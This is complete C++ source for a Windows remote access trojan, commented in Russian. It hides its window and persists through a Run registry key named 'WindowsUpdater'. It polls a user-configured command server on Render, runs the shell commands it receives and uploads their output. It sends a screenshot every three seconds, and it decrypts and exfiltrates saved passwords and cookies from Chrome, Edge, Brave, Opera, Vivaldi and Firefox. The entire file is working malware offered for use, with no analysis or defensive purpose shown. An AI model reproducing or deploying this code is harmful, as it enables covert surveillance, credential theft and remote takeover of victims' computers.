// rat_local.cpp — reverse rat с C2 на Render
#define _CRT_SECURE_NO_WARNINGS
#define WIN32_LEAN_AND_MEAN

#include <winsock2.h>
#include <windows.h>
#include <winhttp.h>
#include <shlobj.h>
#include <gdiplus.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <sqlite3.h>

#include <string>
#include <vector>
#include <fstream>
#include <sstream>
#include <cstdio>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "bcrypt.lib")

// ============================================================
//                     НАСТРОЙКИ
// ============================================================
// ВПИШИ СЮДА СВОЙ ДОМЕН С RENDER (БЕЗ https://)
static const wchar_t* C2_HOST = L"твой-домен.onrender.com"; 
static const int C2_PORT = 443; // Render всегда работает по HTTPS (443)
// ============================================================

// ============================================================
//                     HTTPS ЗАПРОСЫ
// ============================================================

struct HttpResult {
    int status = 0;
    std::string body;
};

static HttpResult httpRequest(const std::wstring& method,
                              const std::wstring& path,
                              const std::string& postBody,
                              bool post) {
    HttpResult r;

    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                                     WINHTTP_ACCESS_TYPE_NO_PROXY,
                                     WINHTTP_NO_PROXY_NAME,
                                     WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return r;

    HINTERNET hConnect = WinHttpConnect(hSession, C2_HOST, C2_PORT, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return r; }

    // ВАЖНО: WINHTTP_FLAG_SECURE для HTTPS
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, method.c_str(), path.c_str(),
                                            nullptr, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            WINHTTP_FLAG_SECURE);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return r;
    }

    // Render требует TLS 1.2
    DWORD dwProtocols = WINHTTP_FLAG_SECURE_PROTOCOL_TLS1_2;
    WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURE_PROTOCOLS, &dwProtocols, sizeof(dwProtocols));

    // Таймауты (15 секунд на коннект, ожидание ответа, отправку и прием)
    WinHttpSetTimeouts(hRequest, 15000, 15000, 15000, 15000);

    BOOL ok;
    if (post) {
        std::wstring hdrs = L"Content-Type: application/json\r\n";
        ok = WinHttpSendRequest(hRequest, hdrs.c_str(), -1L,
            (LPVOID)postBody.c_str(), (DWORD)postBody.size(),
            (DWORD)postBody.size(), 0);
    } else {
        ok = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    }

    if (ok && WinHttpReceiveResponse(hRequest, nullptr)) {
        DWORD statusCode = 0, sz = sizeof(statusCode);
        WinHttpQueryHeaders(hRequest,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            WINHTTP_HEADER_NAME_BY_INDEX, &statusCode, &sz, WINHTTP_NO_HEADER_INDEX);
        r.status = (int)statusCode;

        DWORD avail = 0;
        do {
            avail = 0;
            if (!WinHttpQueryDataAvailable(hRequest, &avail)) break;
            if (!avail) break;
            std::string chunk(avail, 0);
            DWORD read = 0;
            if (!WinHttpReadData(hRequest, &chunk[0], avail, &read)) break;
            chunk.resize(read);
            r.body += chunk;
        } while (avail > 0);
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return r;
}

// ============================================================
//                     JSON ХЕЛПЕРЫ
// ============================================================
static std::string jsonEscape(const std::string& s) {
    std::string o;
    for (char c : s) {
        switch (c) {
            case '"':  o += "\\\""; break;
            case '\\': o += "\\\\"; break;
            case '\n': o += "\\n";  break;
            case '\r': o += "\\r";  break;
            case '\t': o += "\\t";  break;
            default:
                if ((unsigned char)c < 0x20) { char b[8]; sprintf(b, "\\u%04x", (unsigned char)c); o += b; }
                else o += c;
        }
    }
    return o;
}

// ============================================================
//                     СИСТЕМА
// ============================================================
static std::string getId() {
    char host[256] = {0};
    DWORD sz = sizeof(host);
    GetComputerNameA(host, &sz);
    return std::string(host);
}

static std::string getInfo() {
    char host[256] = {0}, user[256] = {0};
    DWORD sz = sizeof(host); GetComputerNameA(host, &sz);
    sz = sizeof(user); GetUserNameA(user, &sz);
    return std::string("{\"host\":\"") + host + "\",\"user\":\"" + user + "\"}";
}

static std::string runCmd(const std::string& cmd) {
    std::string result;
    SECURITY_ATTRIBUTES sa{ sizeof(sa), nullptr, TRUE };
    HANDLE rd, wr;
    if (!CreatePipe(&rd, &wr, &sa, 0)) return "[pipe failed]";
    SetHandleInformation(rd, HANDLE_FLAG_INHERIT, 0);
    STARTUPINFOA si{}; si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = wr; si.hStdError = wr;
    PROCESS_INFORMATION pi{};
    std::string full = "cmd.exe /c " + cmd;
    if (!CreateProcessA(nullptr, (LPSTR)full.c_str(), nullptr, nullptr, TRUE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        CloseHandle(rd); CloseHandle(wr);
        return "[error]";
    }
    CloseHandle(wr);
    char buf[4096]; DWORD read;
    while (ReadFile(rd, buf, sizeof(buf), &read, nullptr) && read > 0)
        result.append(buf, read);
    WaitForSingleObject(pi.hProcess, 10000);
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread); CloseHandle(rd);
    return result;
}

// ============================================================
//                     СКРИНШОТ
// ============================================================
static int GetEncoderClsid(const WCHAR* format, CLSID* pClsid) {
    UINT num = 0, size = 0;
    Gdiplus::GetImageEncodersSize(&num, &size);
    if (!size) return -1;
    auto* info = (Gdiplus::ImageCodecInfo*)malloc(size);
    Gdiplus::GetImageEncoders(num, size, info);
    for (UINT i = 0; i < num; i++) {
        if (!wcscmp(info[i].MimeType, format)) { *pClsid = info[i].Clsid; free(info); return i; }
    }
    free(info);
    return -1;
}

static std::string getScreenshotBase64() {
    int w = GetSystemMetrics(SM_CXSCREEN), h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(nullptr);
    HDC mem = CreateCompatibleDC(hdc);
    HBITMAP bmp = CreateCompatibleBitmap(hdc, w, h);
    SelectObject(mem, bmp);
    BitBlt(mem, 0, 0, w, h, hdc, 0, 0, SRCCOPY);

    Gdiplus::Bitmap gb(bmp, nullptr);
    CLSID clsid;
    std::string result;
    if (GetEncoderClsid(L"image/jpeg", &clsid) >= 0) {
        IStream* stream = nullptr;
        if (CreateStreamOnHGlobal(nullptr, TRUE, &stream) == S_OK) {
            gb.Save(stream, &clsid, nullptr);
            HGLOBAL hg = nullptr;
            GetHGlobalFromStream(stream, &hg);
            SIZE_T sz = GlobalSize(hg);
            void* p = GlobalLock(hg);
            if (p) {
                DWORD b64len = 0;
                CryptBinaryToStringA((BYTE*)p, (DWORD)sz, CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, nullptr, &b64len);
                result.resize(b64len);
                CryptBinaryToStringA((BYTE*)p, (DWORD)sz, CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, &result[0], &b64len);
                result.resize(b64len);
                GlobalUnlock(hg);
            }
            stream->Release();
        }
    }
    DeleteObject(bmp); DeleteDC(mem); ReleaseDC(nullptr, hdc);
    return result;
}

// ============================================================
//                     БРАУЗЕРНЫЙ СБОР
// ============================================================
static std::vector<BYTE> dpapiDecrypt(const std::vector<BYTE>& data) {
    std::vector<BYTE> r;
    if (data.empty()) return r;
    DATA_BLOB in{ (DWORD)data.size(), (BYTE*)data.data() };
    DATA_BLOB out{};
    if (CryptUnprotectData(&in, nullptr, nullptr, nullptr, nullptr, 0, &out)) {
        r.assign(out.pbData, out.pbData + out.cbData);
        LocalFree(out.pbData);
    }
    return r;
}

static std::string decryptChromiumGCM(const std::vector<BYTE>& blob, const std::vector<BYTE>& masterKey) {
    if (blob.size() < 31) return "";
    if (memcmp(blob.data(), "v10", 3) != 0 && memcmp(blob.data(), "v11", 3) != 0) return "";
    const BYTE* nonce = blob.data() + 3;
    ULONG ctLen = (ULONG)blob.size() - 31;
    const BYTE* ct  = blob.data() + 15;
    const BYTE* tag = blob.data() + blob.size() - 16;
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    if (BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, nullptr, 0) != 0) return "";
    std::string result;
    BCRYPT_KEY_HANDLE hKey = nullptr;
    if (BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0) == 0 &&
        BCryptGenerateSymmetricKey(hAlg, &hKey, nullptr, 0, (PUCHAR)masterKey.data(), (ULONG)masterKey.size(), 0) == 0) {
        BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
        BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
        authInfo.pbNonce = (PUCHAR)nonce; authInfo.cbNonce = 12;
        authInfo.pbTag = (PUCHAR)tag; authInfo.cbTag = 16;
        std::vector<BYTE> plain(ctLen);
        ULONG outLen = 0;
        if (BCryptDecrypt(hKey, (PUCHAR)ct, ctLen, &authInfo, nullptr, 0, plain.data(), ctLen, &outLen, 0) == 0)
            result.assign((char*)plain.data(), outLen);
        BCryptDestroyKey(hKey);
    }
    BCryptCloseAlgorithmProvider(hAlg, 0);
    return result;
}

static std::string decryptChromiumCBC(const std::vector<BYTE>& blob, const std::vector<BYTE>& masterKey) {
    if (blob.size() < 19 || memcmp(blob.data(), "v10", 3) != 0) return "";
    BYTE key[16] = {0};
    HCRYPTPROV hProv = 0; HCRYPTHASH hHash = 0;
    CryptAcquireContext(&hProv, nullptr, nullptr, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT);
    CryptCreateHash(hProv, CALG_SHA1, 0, 0, &hHash);
    CryptHashData(hHash, masterKey.data(), (DWORD)masterKey.size(), 0);
    CryptHashData(hHash, (BYTE*)"saltysalt", 9, 0);
    DWORD keyLen = 16; CryptGetHashParam(hHash, HP_HASHVAL, key, &keyLen, 0);
    CryptDestroyHash(hHash); CryptReleaseContext(hProv, 0);
    BYTE iv[16]; memset(iv, ' ', 16);
    std::string result;
    BCRYPT_ALG_HANDLE hAlg = nullptr; BCRYPT_KEY_HANDLE bKey = nullptr;
    if (BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, nullptr, 0) == 0) {
        BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
        BCryptGenerateSymmetricKey(hAlg, &bKey, nullptr, 0, key, 16, 0);
        std::vector<BYTE> ct(blob.begin() + 3, blob.end());
        std::vector<BYTE> plain(ct.size() + 16);
        ULONG outLen = 0;
        if (BCryptDecrypt(bKey, ct.data(), (ULONG)ct.size(), nullptr, iv, 16, plain.data(), (ULONG)plain.size(), &outLen, 0) == 0) {
            if (outLen > 0) { BYTE pad = plain[outLen - 1]; if (pad > 0 && pad <= 16) outLen -= pad; }
            result.assign((char*)plain.data(), outLen);
        }
        BCryptDestroyKey(bKey); BCryptCloseAlgorithmProvider(hAlg, 0);
    }
    return result;
}

static std::string decryptChromiumValue(const std::vector<BYTE>& blob, const std::vector<BYTE>& masterKey) {
    if (blob.empty()) return "";
    if (blob.size() >= 3 && (memcmp(blob.data(), "v10", 3) == 0 || memcmp(blob.data(), "v11", 3) == 0)) {
        std::string r = decryptChromiumGCM(blob, masterKey);
        if (!r.empty()) return r;
        return decryptChromiumCBC(blob, masterKey);
    }
    return std::string((char*)blob.data(), blob.size());
}

static std::vector<BYTE> getChromiumMasterKey(const std::string& userDataPath) {
    std::string lsPath = userDataPath + "\\Local State";
    std::ifstream f(lsPath);
    if (!f) return {};
    std::string json((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    size_t p = json.find("\"encrypted_key\":\"");
    if (p == std::string::npos) return {};
    p += 17;
    size_t end = json.find('"', p);
    if (end == std::string::npos) return {};
    std::string b64 = json.substr(p, end - p);
    DWORD outLen = 0;
    CryptStringToBinaryA(b64.c_str(), 0, CRYPT_STRING_BASE64, nullptr, &outLen, nullptr, nullptr);
    if (outLen == 0) return {};
    std::vector<BYTE> encrypted(outLen);
    CryptStringToBinaryA(b64.c_str(), 0, CRYPT_STRING_BASE64, encrypted.data(), &outLen, nullptr, nullptr);
    encrypted.resize(outLen);
    if (encrypted.size() > 5 && memcmp(encrypted.data(), "DPAPI", 5) == 0)
        encrypted.erase(encrypted.begin(), encrypted.begin() + 5);
    return dpapiDecrypt(encrypted);
}

static int sqliteCallback(void* data, int argc, char** argv, char** colNames) {
    auto* rows = (std::vector<std::vector<std::string>>*)data;
    std::vector<std::string> r;
    for (int i = 0; i < argc; i++) r.push_back(argv[i] ? argv[i] : "");
    rows->push_back(r);
    return 0;
}

static std::vector<std::vector<std::string>> runSql(sqlite3* db, const std::string& query) {
    std::vector<std::vector<std::string>> rows;
    sqlite3_exec(db, query.c_str(), sqliteCallback, &rows, nullptr);
    return rows;
}

static std::string dumpChromiumBrowser(const std::string& name, const std::string& userDataPath) {
    std::string out;
    if (GetFileAttributesA(userDataPath.c_str()) == INVALID_FILE_ATTRIBUTES) return "";
    std::vector<BYTE> masterKey = getChromiumMasterKey(userDataPath);
    if (masterKey.empty()) return "\n=== " + name + " ===\n[no master key]\n";
    std::string profilePath = userDataPath + "\\Default";
    std::string loginDb = profilePath + "\\Login Data";
    if (GetFileAttributesA(loginDb.c_str()) != INVALID_FILE_ATTRIBUTES) {
        std::string loginCopy = loginDb + ".nyx.tmp";
        if (CopyFileA(loginDb.c_str(), loginCopy.c_str(), FALSE)) {
            out += "\n=== " + name + " LOGINS ===\n";
            sqlite3* db = nullptr;
            if (sqlite3_open_v2(loginCopy.c_str(), &db, SQLITE_OPEN_READONLY, nullptr) == SQLITE_OK) {
                auto rows = runSql(db, "SELECT origin_url,username_value,password_value FROM logins");
                for (auto& r : rows) {
                    if (r.size() < 3) continue;
                    std::vector<BYTE> blob(r[2].begin(), r[2].end());
                    std::string pass = decryptChromiumValue(blob, masterKey);
                    if (r[1].empty() && pass.empty()) continue;
                    out += r[0] + "\n  user: " + r[1] + "\n  pass: " + pass + "\n";
                }
                sqlite3_close(db);
            }
            DeleteFileA(loginCopy.c_str());
        }
    }
    std::string cookieDb = profilePath + "\\Network\\Cookies";
    if (GetFileAttributesA(cookieDb.c_str()) == INVALID_FILE_ATTRIBUTES) cookieDb = profilePath + "\\Cookies";
    if (GetFileAttributesA(cookieDb.c_str()) != INVALID_FILE_ATTRIBUTES) {
        std::string cookieCopy = cookieDb + ".nyx.tmp";
        if (CopyFileA(cookieDb.c_str(), cookieCopy.c_str(), FALSE)) {
            out += "\n=== " + name + " COOKIES ===\n";
            sqlite3* db = nullptr;
            if (sqlite3_open_v2(cookieCopy.c_str(), &db, SQLITE_OPEN_READONLY, nullptr) == SQLITE_OK) {
                auto rows = runSql(db, "SELECT host_key,name,encrypted_value,path FROM cookies");
                for (auto& r : rows) {
                    if (r.size() < 4) continue;
                    std::vector<BYTE> blob(r[2].begin(), r[2].end());
                    std::string value = decryptChromiumValue(blob, masterKey);
                    if (value.empty()) continue;
                    out += r[0] + "\t" + r[1] + "=" + value + "\tpath=" + r[3] + "\n";
                }
                sqlite3_close(db);
            }
            DeleteFileA(cookieCopy.c_str());
        }
    }
    return out;
}

static std::string dumpFirefox(const std::string& ffRoot) {
    if (GetFileAttributesA(ffRoot.c_str()) == INVALID_FILE_ATTRIBUTES) return "";
    std::string out = "\n=== FIREFOX ===\n";
    std::vector<std::string> profiles;
    std::ifstream ini(ffRoot + "\\profiles.ini");
    std::string line;
    while (std::getline(ini, line)) {
        if (line.rfind("Path=", 0) == 0) {
            std::string p = line.substr(5);
            if (p.size() > 1 && (p[1] == ':' || p[0] == '\\')) profiles.push_back(p);
            else profiles.push_back(ffRoot + "\\" + p);
        }
    }
    for (auto& prof : profiles) {
        std::ifstream lf(prof + "\\logins.json");
        if (lf) {
            std::string content((std::istreambuf_iterator<char>(lf)), std::istreambuf_iterator<char>());
            out += "[profile] " + prof + "\nlogins.json:\n" + content.substr(0, 16000) + "\n\n";
        }
        std::string ck = prof + "\\cookies.sqlite";
        std::string ckCopy = ck + ".nyx.tmp";
        if (CopyFileA(ck.c_str(), ckCopy.c_str(), FALSE)) {
            sqlite3* db = nullptr;
            if (sqlite3_open_v2(ckCopy.c_str(), &db, SQLITE_OPEN_READONLY, nullptr) == SQLITE_OK) {
                auto rows = runSql(db, "SELECT host,name,value,path FROM moz_cookies");
                out += "[cookies] " + prof + "\n";
                for (auto& r : rows) {
                    if (r.size() < 4) continue;
                    out += r[0] + "\t" + r[1] + "=" + r[2] + "\tpath=" + r[3] + "\n";
                }
                sqlite3_close(db);
            }
            DeleteFileA(ckCopy.c_str());
        }
    }
    return out;
}

static std::string stealBrowsers() {
    std::string all;
    char* appdata = getenv("LOCALAPPDATA");
    char* roaming = getenv("APPDATA");
    std::string la = appdata ? appdata : "";
    std::string ro = roaming ? roaming : "";
    all += dumpChromiumBrowser("CHROME", la + "\\Google\\Chrome\\User Data");
    all += dumpChromiumBrowser("EDGE", la + "\\Microsoft\\Edge\\User Data");
    all += dumpChromiumBrowser("BRAVE", la + "\\BraveSoftware\\Brave-Browser\\User Data");
    all += dumpChromiumBrowser("OPERA", ro + "\\Opera Software\\Opera Stable");
    all += dumpChromiumBrowser("VIVALDI", la + "\\Vivaldi\\User Data");
    all += dumpFirefox(ro + "\\Mozilla\\Firefox");
    return all;
}

// ============================================================
//                     ПАРСИНГ JSON
// ============================================================
static std::string extractJsonValue(const std::string& json, const std::string& key) {
    size_t pos = json.find("\"" + key + "\":\"");
    if (pos == std::string::npos) return "";
    pos += key.length() + 4;
    size_t end = json.find('"', pos);
    if (end == std::string::npos) return "";
    return json.substr(pos, end - pos);
}

// ============================================================
//                     MAIN
// ============================================================
int main() {
    // Скрываем консоль
    ShowWindow(GetConsoleWindow(), SW_HIDE);

    // Автозапуск в реестре
    char path[MAX_PATH];
    GetModuleFileNameA(nullptr, path, MAX_PATH);
    HKEY k;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &k) == ERROR_SUCCESS) {
        RegSetValueExA(k, "WindowsUpdater", 0, REG_SZ, (BYTE*)path, (DWORD)strlen(path) + 1);
        RegCloseKey(k);
    }

    Gdiplus::GdiplusStartupInput gsi;
    ULONG_PTR gdipToken = 0;
    Gdiplus::GdiplusStartup(&gdipToken, &gsi, nullptr);

    std::string id = getId();
    std::string info = getInfo();

    while (true) {
        // 1. Checkin — получаем команду с сервера
        std::string body = "{\"id\":\"" + jsonEscape(id) + "\",\"info\":" + info + "}";
        HttpResult r = httpRequest(L"POST", L"/api/checkin", body, true);
        
        if (r.status == 200 && !r.body.empty()) {
            std::string cmd = extractJsonValue(r.body, "cmd");
            if (!cmd.empty() && cmd != "null") {
                if (cmd == "__browsers__") {
                    std::string browsers = stealBrowsers();
                    std::string logBody = "{\"id\":\"" + jsonEscape(id) + "\",\"text\":\"" + jsonEscape(browsers) + "\"}";
                    httpRequest(L"POST", L"/api/upload_log", logBody, true);
                } else {
                    std::string out = runCmd(cmd);
                    std::string logBody = "{\"id\":\"" + jsonEscape(id) + "\",\"text\":\"" + jsonEscape(out) + "\"}";
                    httpRequest(L"POST", L"/api/upload_log", logBody, true);
                }
            }
        }

        // 2. Скриншот (раз в 3 секунды)
        static DWORD lastScreen = 0;
        if (GetTickCount() - lastScreen > 3000) {
            std::string screen = getScreenshotBase64();
            if (!screen.empty()) {
                std::string screenBody = "{\"id\":\"" + jsonEscape(id) + "\",\"image\":\"" + screen + "\"}";
                httpRequest(L"POST", L"/api/upload_screen", screenBody, true);
            }
            lastScreen = GetTickCount();
        }

        // 3. Пауза между циклами (1 секунда)
        Sleep(1000);
    }

    Gdiplus::GdiplusShutdown(gdipToken);
    return 0;
}